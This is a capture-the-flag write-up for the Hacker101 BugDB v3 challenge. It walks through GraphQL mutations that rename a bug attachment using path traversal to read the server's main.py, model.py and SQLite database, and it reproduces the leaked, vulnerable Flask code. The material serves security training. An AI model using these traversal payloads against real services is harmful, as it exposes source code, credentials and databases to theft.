# BugDB v3 - FLAG0

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-15E32CB8F23C5BB5`
> Repository: testert1ng/hacker101-ctf
> Original path: bugdb_v3/flag0/README.md
> Source: https://github.com/testert1ng/hacker101-ctf/blob/dabdea75ac6d72ae5796e5809f4a9330ff9ec301/bugdb_v3/flag0/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Hacker 101 CTF
**Difficulty:** 

## Description

Pretty much same as [BugDB v1][1] and [v2][2]. But this one also need to combine with arbitary file reading.

## Concept

Pretty much same as [BugDB v1][1] and [v2][2]. But this one also need to combine with arbitary file reading.

## Objective

Reproduce the documented solution for BugDB v3 - FLAG0 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- query
- attachFile
- modifyAttachment
- modifyAttachment (command 2)

## Tools

python, file

## Phases

### analysis: query

There is attachments available. But initially they are all empty.

Documented artifact:
query{
  user{
    edges{
      node{
        id
        username
        bugs{
          edges{
            node{
              id
              private
              reporterId
              attachments{
                edges{
                  node{
                    id
                    bugId
                    filename
                  }
                }
              }
            }
          }
        }
      }
    }
  }
}

### analysis: attachFile

Try attach a file. And make a query again, will see a new attachment is available. It seems we can read the file somewhere. http://127.0.0.1/xxxxxxxxxx/attachments/1 So looks like the file name is binding with the id.

Documented artifact:
mutation{
  attachFile(bugId:1, contents:"test"){
    ok
  }
}

### analysis: modifyAttachment

Try modify filename. And make a query again, will see file name is changed to ../main.py. Go read the attachment again. http://127.0.0.1/xxxxxxxxxx/attachments/1 Here we got the whole main.py file.

Documented artifact:
mutation{
  modifyAttachment(id:1, filename:"../main.py"){
    ok
  }
}

### analysis: modifyAttachment (command 2)

Try modify filename. And make a query again, will see file name is changed to ../main.py. Go read the attachment again. http://127.0.0.1/xxxxxxxxxx/attachments/1 Here we got the whole main.py file.

```python
from flask import Flask, abort, redirect, request, Response 
from flask_graphql import GraphQLView 
from model import db_session, Attachment 
from schema import schema 

app = Flask(__name__) 

@app.route('/') 
def main(): 
  return 'GraphiQL' 

@app.route('/attachment/')
@app.route('/attachments/') 
def attachment(id): 
  attachment = Attachment.query.filter_by(id=id).first() 
  return file('attachments/%s' % attachment.filename, 'r').read() 

app.add_url_rule('/graphql', view_func=GraphQLView.as_view('graphql', schema=schema, graphiql=True, context={'session': db_session})) 

if __name__ == "__main__": 
  app.run(host='0.0.0.0', port=80)
```

### analysis: Read model

It looks model contains some interesting thing with db_session. Try read this file again. Go read the attachment again. http://127.0.0.1/xxxxxxxxxx/attachments/1 Here we got the model.py file.

Documented artifact:
mutation{
  modifyAttachment(id:1, filename:"../model.py"){
    ok
  }
}

### analysis: Read model (command 2)

It looks model contains some interesting thing with db_session. Try read this file again. Go read the attachment again. http://127.0.0.1/xxxxxxxxxx/attachments/1 Here we got the model.py file.

```python
from sqlalchemy import create_engine 
from sqlalchemy.ext.declarative import declarative_base 
from sqlalchemy.orm import relationship, scoped_session, sessionmaker 
from sqlalchemy import Column, DateTime, ForeignKey, Boolean, Integer, Text, func, String 

engine = create_engine('sqlite:///level18.db', convert_unicode=True) 
db_session = scoped_session(sessionmaker(autocommit=False, autoflush=False, bind=engine)) 
Base = declarative_base() 
Base.query = db_session.query_property() 

class User(Base): 
  __tablename__ = 'users' 
  id = Column(Integer, primary_key=True) 
  username = Column(String(255)) 
  password = <REDACTED_SECRET> 
  bugs = relationship('Bug', primaryjoin='Bug.reporter_id==User.id') 

class Bug(Base): 
  __tablename__ = 'bugs' 
  id = Column(Integer, primary_key=True) 
  reporter_id = Column(Integer, ForeignKey('users.id')) 
  reporter = relationship(User, primaryjoin=reporter_id == User.id) 
  text = Column(Text(65536)) private = Column(Boolean()) 
  attachments = relationship('Attachment', primaryjoin='Attachment.bug_id==Bug.id') 

class Attachment(Base): 
  __tablename__ = 'attachments' 
  id = Column(Integer, primary_key=True) 
  bug_id = Column(Integer, ForeignKey('bugs.id')) 
  bug = relationship(Bug, primaryjoin=bug_id == Bug.id) 
  filename = Column(String(255))
```

### flag_recovery: 0x02 FLAG

There is a level18.db file available here. So let go get it again. Get the FLAG [1]: ../../bugdb_v1/flag0 [2]: ../../bugdb_v2/flag0

Documented artifact:
mutation{
  modifyAttachment(id:1, filename:"../level18.db"){
    ok
  }
}

## Source

- Repository: `testert1ng/hacker101-ctf`
- Path: `bugdb_v3/flag0/README.md`
- Commit: `dabdea75ac6d72ae5796e5809f4a9330ff9ec301`
- URL: https://github.com/testert1ng/hacker101-ctf/blob/dabdea75ac6d72ae5796e5809f4a9330ff9ec301/bugdb_v3/flag0/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
